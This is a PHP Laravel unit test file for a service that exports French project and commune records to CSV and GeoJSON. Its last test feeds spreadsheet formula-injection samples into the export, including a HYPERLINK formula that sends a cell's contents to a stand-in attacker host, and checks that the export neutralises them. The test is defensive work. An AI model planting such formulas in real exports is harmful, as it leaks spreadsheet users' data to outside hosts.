<?php

namespace Tests\Unit;

use App\Models\Commune;
use App\Models\Projet;
use App\Services\ExportService;
use Illuminate\Foundation\Testing\DatabaseMigrations;
use League\Csv\Reader;
use Tests\TestCase;

class ExportServiceTest extends TestCase
{
    use DatabaseMigrations;

    public function test_csv_export_contains_header_and_rows(): void
    {
        $projet = Projet::create([
            'id' => 'abc-export',
            'nom' => 'ABC Export',
            'structure_porteuse' => 'Mairie de Test',
            'annee_debut' => 2021,
            'statut' => 'en_cours',
            'source' => 'data.gouv',
        ]);
        Commune::create([
            'projet_id' => $projet->id,
            'code_geographique' => '10001',
            'libelle_geographique' => 'Test',
            'departement' => '01',
            'libelle_departement' => 'Ain',
            'region' => 'Auvergne-Rhône-Alpes',
            'lon' => 2.35,
            'lat' => 48.85,
        ]);

        $csv = app(ExportService::class)->export('csv');

        $lines = explode("\n", trim($csv));
        $this->assertSame(
            'id;nom;structure_porteuse;type_de_structure_porteuse;annee_debut;statut;categorie;note;nb_communes;departement;region;source;ami_ofb;url_page',
            $lines[0],
        );

        // league/csv quote les champs contenant espaces/séparateurs (comportement
        // fputcsv) : on valide par relecture plutôt que par sous-chaîne brute.
        $records = $this->lireCsv($csv);
        $this->assertCount(1, $records);
        $this->assertSame('abc-export', $records[0]['id']);
        $this->assertSame('ABC Export', $records[0]['nom']);
        $this->assertSame('Mairie de Test', $records[0]['structure_porteuse']);
        $this->assertSame('En cours', $records[0]['categorie']);
        $this->assertSame('1', $records[0]['nb_communes']);
        $this->assertSame('Ain', $records[0]['departement']);
        $this->assertSame('Auvergne-Rhône-Alpes', $records[0]['region']);
    }

    public function test_geojson_export_contains_features(): void
    {
        $projet = Projet::create([
            'id' => 'abc-export-json',
            'nom' => 'ABC Export JSON',
            'statut' => 'termine',
            'source' => 'data.gouv',
        ]);
        Commune::create([
            'projet_id' => $projet->id,
            'code_geographique' => '10002',
            'libelle_geographique' => 'Test',
            'lon' => 2.35,
            'lat' => 48.85,
        ]);

        $geojson = json_decode(app(ExportService::class)->export('geojson'), true);

        $this->assertSame('FeatureCollection', $geojson['type']);
        $this->assertCount(1, $geojson['features']);
        $this->assertSame('abc-export-json', $geojson['features'][0]['properties']['projet_id']);
    }

    public function test_unknown_format_throws(): void
    {
        $this->expectException(\InvalidArgumentException::class);
        app(ExportService::class)->export('xml');
    }

    private function lireCsv(string $csv): array
    {
        $reader = Reader::createFromString($csv);
        $reader->setDelimiter(';');
        $reader->setHeaderOffset(0);

        return array_values(iterator_to_array($reader->getRecords()));
    }

    public function test_m35_champs_avec_separateurs_guillemets_et_retours_sont_preserves(): void
    {
        Projet::create([
            'id' => 'abc-m35-csv',
            'nom' => "ABC; \"guillemets\"\net retour\r\nligne",
            'structure_porteuse' => 'Association; loi 1901',
            'statut' => 'en_cours',
            'source' => 'data.gouv',
        ]);

        $records = $this->lireCsv(app(ExportService::class)->export('csv'));

        $this->assertCount(1, $records);
        // Round-trip league/csv : chaque champ est retrouvé à l'identique,
        // y compris les « ; », guillemets et CRLF qui cassait l'ancien export.
        $this->assertSame("ABC; \"guillemets\"\net retour\r\nligne", $records[0]['nom']);
        $this->assertSame('Association; loi 1901', $records[0]['structure_porteuse']);
        $this->assertSame('abc-m35-csv', $records[0]['id']);
    }

    public function test_m35_formules_tableur_neutralisees(): void
    {
        foreach (['=HYPERLINK("https://attaquant.example/"&A2)', '+cmd', '-2+3', '@SUM(A1)', "  \t=1+1"] as $i => $nom) {
            Projet::create([
                'id' => 'abc-m35-f'.$i,
                'nom' => $nom,
                'statut' => 'en_cours',
                'source' => 'data.gouv',
            ]);
        }
        Projet::create([
            'id' => 'abc-m35-ok',
            'nom' => 'ABC normal (2020-2023)',
            'statut' => 'en_cours',
            'source' => 'data.gouv',
        ]);

        $records = $this->lireCsv(app(ExportService::class)->export('csv'));
        $parId = [];
        foreach ($records as $r) {
            $parId[$r['id']] = $r['nom'];
        }

        foreach (['=HYPERLINK("https://attaquant.example/"&A2)', '+cmd', '-2+3', '@SUM(A1)', "  \t=1+1"] as $i => $nom) {
            // Préfixe apostrophe : le tableur affiche le texte littéral.
            $this->assertSame("'".$nom, $parId['abc-m35-f'.$i]);
        }
        // Un nom légitime n'est pas modifié.
        $this->assertSame('ABC normal (2020-2023)', $parId['abc-m35-ok']);
    }
}
